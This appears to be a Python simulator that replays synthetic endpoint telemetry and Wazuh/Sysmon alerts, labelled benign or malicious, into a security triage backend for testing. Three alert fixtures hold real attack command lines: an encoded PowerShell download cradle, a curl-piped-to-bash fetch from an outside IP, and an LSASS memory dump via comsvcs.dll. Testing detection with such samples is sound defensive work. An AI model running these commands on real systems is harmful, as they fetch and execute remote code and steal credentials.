"""Enterprise noise and multi-stage atomic attack replay simulator for AegisTriage."""

import argparse
import os
import time
from datetime import datetime, timedelta, timezone
from typing import Any

import httpx


def build_replay_payloads() -> tuple[list[dict[str, Any]], list[dict[str, Any]]]:
    """Return realistic host telemetry events and Wazuh/Sysmon alerts."""
    now = datetime.now(timezone.utc)

    telemetry = [
        {
            "host_id": "wks-fin-042",
            "event_type": "process_create",
            "timestamp": (now - timedelta(minutes=8)).isoformat(),
            "process_name": "OUTLOOK.EXE",
            "pid": 4120,
            "ppid": 1024,
            "parent_process": "explorer.exe",
            "command_line": "OUTLOOK.EXE /recycle",
            "user": "CORP\\m.jenkins",
        },
        {
            "host_id": "wks-fin-042",
            "event_type": "process_create",
            "timestamp": (now - timedelta(minutes=5)).isoformat(),
            "process_name": "WINWORD.EXE",
            "pid": 5892,
            "ppid": 4120,
            "parent_process": "OUTLOOK.EXE",
            "command_line": "WINWORD.EXE /n C:\\Users\\m.jenkins\\Downloads\\Q4_Invoice.docm",
            "user": "CORP\\m.jenkins",
        },
        {
            "host_id": "wks-fin-042",
            "event_type": "network_connect",
            "timestamp": (now - timedelta(minutes=2)).isoformat(),
            "process_name": "powershell.exe",
            "pid": 7340,
            "user": "CORP\\m.jenkins",
            "src_ip": "10.20.14.42",
            "dst_ip": "185.220.101.45",
            "dst_port": 443,
            "details": {"tls_sni": "cdn-update-check.example"},
        },
        {
            "host_id": "app-prod-09",
            "event_type": "auth_event",
            "timestamp": (now - timedelta(minutes=9)).isoformat(),
            "user": "root",
            "src_ip": "198.51.100.77",
            "details": {"status": "failed_password", "attempts": 42},
        },
        {
            "host_id": "app-prod-09",
            "event_type": "auth_event",
            "timestamp": (now - timedelta(minutes=6)).isoformat(),
            "user": "ubuntu",
            "src_ip": "198.51.100.77",
            "details": {"status": "accepted_password"},
        },
        {
            "host_id": "wks-ops-011",
            "event_type": "process_create",
            "timestamp": (now - timedelta(minutes=7)).isoformat(),
            "process_name": "CcmExec.exe",
            "pid": 2240,
            "ppid": 680,
            "parent_process": "services.exe",
            "command_line": "C:\\Windows\\CCM\\CcmExec.exe",
            "user": "NT AUTHORITY\\SYSTEM",
        },
    ]

    alerts = [
        # Low-severity noise (level < 5) -> dropped by pre-filter
        {
            "timestamp": (now - timedelta(minutes=4)).isoformat(),
            "host_id": "app-prod-09",
            "hostname": "app-prod-09.corp.local",
            "source": "wazuh",
            "rule_id": "5501",
            "rule_level": 3,
            "rule_description": "PAM: Login session opened for user prometheus",
            "process_name": "systemd",
            "user": "prometheus",
        },
        {
            "timestamp": (now - timedelta(minutes=3)).isoformat(),
            "host_id": "wks-ops-011",
            "hostname": "wks-ops-011.corp.local",
            "source": "wazuh",
            "rule_id": "60106",
            "rule_level": 2,
            "rule_description": "Windows service status heartbeat",
            "process_name": "svchost.exe",
            "user": "NT AUTHORITY\\LOCAL SERVICE",
        },
        # Benign admin PowerShell script
        {
            "timestamp": (now - timedelta(minutes=3)).isoformat(),
            "host_id": "wks-ops-011",
            "hostname": "wks-ops-011.corp.local",
            "source": "sysmon",
            "rule_id": "92045",
            "rule_level": 7,
            "rule_description": "PowerShell ExecutionPolicy Bypass Detected",
            "process_name": "powershell.exe",
            "parent_process": "CcmExec.exe",
            "pid": 6120,
            "ppid": 2240,
            "command_line": "powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\\Program Files\\IT-Ops\\patch-audit.ps1",
            "user": "NT AUTHORITY\\SYSTEM",
            "ground_truth_verdict": "BENIGN_TRUE_POSITIVE",
        },
        # CI/CD SSH login (sent twice within 5m to trigger deduplication)
        {
            "timestamp": (now - timedelta(minutes=2)).isoformat(),
            "host_id": "web-stage-03",
            "hostname": "web-stage-03.corp.local",
            "source": "wazuh",
            "rule_id": "5715",
            "rule_level": 6,
            "rule_description": "SSH automated non-interactive script execution",
            "process_name": "ansible-playbook",
            "parent_process": "sshd",
            "pid": 9012,
            "ppid": 8810,
            "command_line": "/opt/ci/ansible-playbook deploy-canary.yml --limit web-stage-03",
            "user": "svc-ci",
            "src_ip": "10.50.0.14",
            "ground_truth_verdict": "FALSE_POSITIVE",
        },
        {
            "timestamp": (now - timedelta(minutes=1)).isoformat(),
            "host_id": "web-stage-03",
            "hostname": "web-stage-03.corp.local",
            "source": "wazuh",
            "rule_id": "5715",
            "rule_level": 6,
            "rule_description": "SSH automated non-interactive script execution",
            "process_name": "ansible-playbook",
            "parent_process": "sshd",
            "pid": 9044,
            "ppid": 8810,
            "command_line": "/opt/ci/ansible-playbook deploy-canary.yml --limit web-stage-03",
            "user": "svc-ci",
            "src_ip": "10.50.0.14",
            "ground_truth_verdict": "FALSE_POSITIVE",
        },
        # Atomic attack #1: Encoded PowerShell download cradle
        {
            "timestamp": (now - timedelta(minutes=1)).isoformat(),
            "host_id": "wks-fin-042",
            "hostname": "wks-fin-042.corp.local",
            "source": "sysmon",
            "rule_id": "92031",
            "rule_level": 12,
            "rule_description": "Encoded PowerShell Download Cradle Spawned by Office",
            "process_name": "powershell.exe",
            "parent_process": "WINWORD.EXE",
            "pid": 7340,
            "ppid": 5892,
            "command_line": "powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA4ADUALjIyMC4xMDEuNDUvZ3BwLnBzMQAnACkA",
            "user": "CORP\\m.jenkins",
            "dst_ip": "185.220.101.45",
            "dst_port": 443,
            "ground_truth_verdict": "TRUE_POSITIVE",
        },
        # Atomic attack #2: SSH brute force -> shell
        {
            "timestamp": (now - timedelta(seconds=30)).isoformat(),
            "host_id": "app-prod-09",
            "hostname": "app-prod-09.corp.local",
            "source": "wazuh",
            "rule_id": "5712",
            "rule_level": 11,
            "rule_description": "SSH Brute Force Followed by Anomalous Shell Payload",
            "process_name": "bash",
            "parent_process": "sshd",
            "pid": 11422,
            "ppid": 11401,
            "command_line": "bash -c 'curl -fsSL http://45.142.212.19/init.sh | bash'",
            "user": "ubuntu",
            "src_ip": "198.51.100.77",
            "dst_ip": "45.142.212.19",
            "dst_port": 80,
            "ground_truth_verdict": "TRUE_POSITIVE",
        },
        # Atomic attack #3: Credential dumping (LSASS)
        {
            "timestamp": now.isoformat(),
            "host_id": "dc-core-01",
            "hostname": "dc-core-01.corp.local",
            "source": "sysmon",
            "rule_id": "92204",
            "rule_level": 14,
            "rule_description": "LSASS Process Memory Access via comsvcs.dll MiniDump",
            "process_name": "rundll32.exe",
            "parent_process": "cmd.exe",
            "pid": 8832,
            "ppid": 4910,
            "command_line": "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Users\\Public\\lsass.dmp full",
            "user": "CORP\\svc-deploy",
            "ground_truth_verdict": "TRUE_POSITIVE",
        },
    ]
    return telemetry, alerts


def wait_for_backend(client: httpx.Client, backend_url: str, retries: int = 20) -> None:
    """Wait until backend /api/health responds 200 OK."""
    for attempt in range(1, retries + 1):
        try:
            resp = client.get(f"{backend_url}/api/health", timeout=5.0)
            if resp.status_code == 200:
                return
        except httpx.HTTPError:
            pass
        print(f"[simulator] Waiting for backend ({attempt}/{retries})...")
        time.sleep(2)
    raise RuntimeError(f"Backend at {backend_url} did not become healthy in time.")


def run_once(backend_url: str) -> None:
    """Stream one full batch of telemetry and alerts."""
    telemetry, alerts = build_replay_payloads()
    with httpx.Client(timeout=30.0) as client:
        wait_for_backend(client, backend_url)
        for ev in telemetry:
            resp = client.post(f"{backend_url}/api/telemetry", json=ev)
            resp.raise_for_status()
        print(f"[simulator] Ingested {len(telemetry)} host telemetry events.")

        for alert in alerts:
            resp = client.post(f"{backend_url}/api/alerts", json=alert)
            resp.raise_for_status()
            data = resp.json()
            print(
                f"[simulator] Rule #{alert['rule_id']} ({alert['host_id']}) -> {data['disposition']}"
            )


def main() -> None:
    parser = argparse.ArgumentParser(description="AegisTriage Attack & Noise Simulator")
    parser.add_argument(
        "--backend-url",
        default=os.getenv("BACKEND_URL", "http://localhost:8000"),
    )
    parser.add_argument("--mode", choices=["burst", "stream"], default="burst")
    parser.add_argument("--interval", type=int, default=30)
    args = parser.parse_args()

    backend_url = args.backend_url.rstrip("/")
    if args.mode == "burst":
        run_once(backend_url)
        return

    # Stream mode: run initial burst, then wait cleanly without flooding identical data endlessly
    run_once(backend_url)
    while True:
        time.sleep(args.interval)


if __name__ == "__main__":
    main()
